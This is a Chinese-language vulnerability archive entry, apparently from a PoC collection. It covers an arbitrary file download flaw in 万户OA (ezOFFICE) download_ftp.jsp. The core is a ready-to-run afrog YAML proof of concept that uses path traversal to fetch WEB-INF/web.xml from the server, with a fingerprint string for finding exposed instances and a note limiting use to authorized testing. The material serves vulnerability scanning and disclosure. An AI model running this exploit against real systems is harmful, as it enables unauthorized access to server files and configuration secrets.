---
title: 'wanhu-oa-download-ftp-file-read: 万户OA download_ftp.jsp 任意文件下载漏洞'
cve: ''
severity: 高危
type: ''
vendor: 万户
product: 万户OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-download-ftp-file-read.yaml
biupoc_url: https://poc.biu.life/ti/GWvfkxj9ccbvPaJRPM0wmkk8mR0gH2nol5vVrEbCuHOfA2vdH1wrvqyGJBz4M_6TRjMY4CErwoRlnQaAyLamP9POp3sMXLTaPxadeZgsML0Li1-KcUi_t2_L1tzrwpxwZbRpBw7B_A
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E4%B8%87%E6%88%B7OA-download_ftp.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17677460.html
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20download_ftp.jsp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
- https://qkl.seebug.org/vuldb/ssvid-89567
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/wanhu/wanhu-ezoffice-download-ftp-file-read.yaml
---

# wanhu-oa-download-ftp-file-read: 万户OA download_ftp.jsp 任意文件下载漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GWvfkxj9ccbvPaJRPM0wmkk8mR0gH2nol5vVrEbCuHOfA2vdH1wrvqyGJBz4M_6TRjMY4CErwoRlnQaAyLamP9POp3sMXLTaPxadeZgsML0Li1-KcUi_t2_L1tzrwpxwZbRpBw7B_A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：万户OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

万户OA download_ftp.jsp文件存在任意文件下载漏洞，攻击者通过漏洞可以下载服务器上的任意文件app="万户网络-ezOFFICE"

## PoC

```yaml
id: wanhu-oa-download-ftp-file-read

info:
  name: 万户OA download_ftp.jsp 任意文件下载漏洞
  author: zan8in
  severity: critical
  description: |
    万户OA download_ftp.jsp文件存在任意文件下载漏洞，攻击者通过漏洞可以下载服务器上的任意文件
    app="万户网络-ezOFFICE"
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20download_ftp.jsp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html

rules:
  r0:
    request:
      method: GET
      path: /defaultroot/download_ftp.jsp?path=/../WEB-INF/&name=aaa&FileName=web.xml
    expression: response.status == 200 && response.body.bcontains(b'<web-app') && response.body.bcontains(b'</web-app>') 
expression: r0()
```

独立文件：[`pocs/2025/2025_wanhu-oa-download-ftp-file-read-万户oa-download-ftp-jsp-任意文件下载漏洞.yaml`](../../pocs/2025/2025_wanhu-oa-download-ftp-file-read-万户oa-download-ftp-jsp-任意文件下载漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-download-ftp-file-read.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E4%B8%87%E6%88%B7OA-download_ftp.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17677460.html
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20download_ftp.jsp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
- https://qkl.seebug.org/vuldb/ssvid-89567
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/wanhu/wanhu-ezoffice-download-ftp-file-read.yaml
